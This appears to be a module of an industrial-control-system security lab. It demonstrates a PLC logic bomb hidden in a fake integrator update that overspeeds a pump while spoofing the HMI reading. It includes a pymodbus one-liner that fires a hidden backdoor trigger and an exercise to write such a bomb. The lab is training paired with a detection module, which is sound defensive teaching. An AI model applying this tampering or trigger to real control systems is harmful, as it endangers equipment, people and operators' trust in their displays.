# OT 6 — Break it: a PLC logic bomb disguised as a maintenance update

**Goal:** tamper with the control logic so the plant runs normally for a while,
then quietly overspeeds pump 1 while the HMI keeps showing a calm, normal
reading. This is program tampering (MITRE ATT&CK for ICS **T0836 Modify
Parameter**, **T0856 Spoof Reporting Message**) — the thing you detect in
"Catch it".

> Lab only. The tampered program runs only on the Aquavia lab PLC.

## The integrator update

An "update" from the integrator, `pump_station_v4.st` (NW-4471), is waiting in
the EWS project's `incoming/` folder. Its change-log says: bearing self-test,
steadier HMI display, code clean-up, Modbus map unchanged. Load it with the bomb
timer set short for class (default `3m`; use `1m` to watch it fast):

```bash
./lab scenario ot6-integrator-update 1m
```

```
loading PLC1 program: pump_station_v4.st  (pump_station_v4.st)
PLC1 running pump_station_v4.st
integrator update v4.0 (NW-4471) loaded. It looks fine now; its 'bearing self-test' starts 1m after this load.
```

Watch the process (real values from the PLC, reported over Modbus):

```bash
watch -n2 './lab status | grep process'
```

For the first minute it reads normal — speed 50 %, motor ~55 °C:

```
process: pump1 speed=50%  discharge=3208mbar  flow=35L/s  reservoir=78%  chlorine=0.4mg/L
```

After the delay, the bomb fires. Measured on the lab (arm64 / Colima), reading
PLC 1's registers directly over Modbus — the HMI-facing **speed stays 50**, but
the motor temperature and discharge climb because the motor is really at 130 %:

```
t+0:00  hr10=50 | ir10 speed=50  ir11 temp=19  ir12 head=3208 | ir2 discharge=3208
t+0:30  hr10=50 | ir10 speed=50  ir11 temp=50  ir12 head=3208 | ir2 discharge=3208
t+1:00  hr10=50 | ir10 speed=50  ir11 temp=55  ir12 head=3208 | ir2 discharge=3208
t+1:15  hr10=50 | ir10 speed=50  ir11 temp=61  ir12 head=3208 | ir2 discharge=4088   <- fired
t+1:30  hr10=50 | ir10 speed=50  ir11 temp=92  ir12 head=3208 | ir2 discharge=4088
```

`ir10` (the HMI speed) never moves off 50; `ir11` (motor temp) runs to ~119 °C
and `ir2` (discharge) jumps to 4088 mbar — the tell the attacker could not hide.

![FUXA after the bomb fires: pump 1 speed still 50 and green, motor 118 C](img/ot6-bomb-hmi.jpg)

The control room sees PUMP 1 running at **50 %**, green — but the motor reads
**118 °C** instead of the normal 55 °C. That temperature is the only thing on the
screen that betrays the attack.

## The hidden manual trigger

The bomb also has a backdoor: writing **42** to pump 2's setpoint (HR 20) arms
the overspeed at once, no waiting. HR 20 is a normal operator register, so the
write looks ordinary on the wire:

```bash
./lab scenario ot6-integrator-update 30m      # long timer, so only the trigger fires it
docker exec aquavia-attacker python3 -c "from pymodbus.client import ModbusTcpClient as C; c=C('10.10.1.10'); c.connect(); print(c.write_register(20,42,slave=1))"
```

Within seconds the motor temperature climbs past 90 °C while the HMI speed stays
50 — same payload, triggered on demand.

## Write your own

Exercise [`../exercises/ot6/ex-ot6-logic-bomb/`](../exercises/ot6/ex-ot6-logic-bomb):
a starter program with 6 gaps (a `TON` trigger, an overspeed payload, forged HMI
feedback). Fill them in and load it:

```bash
./lab program load exercises/ot6/ex-ot6-logic-bomb/logic_bomb_starter.st "logic bomb"
```

`./lab program load` compiles on the PLC; if your ST has an error it prints the
compiler message and keeps the previous program running.

Restore the clean plant:

```bash
./lab scenario default
```

Next: [ot6-catch-it.md](ot6-catch-it.md) — detect a changed program with a hash
and a diff, and review the update with an AI assistant.
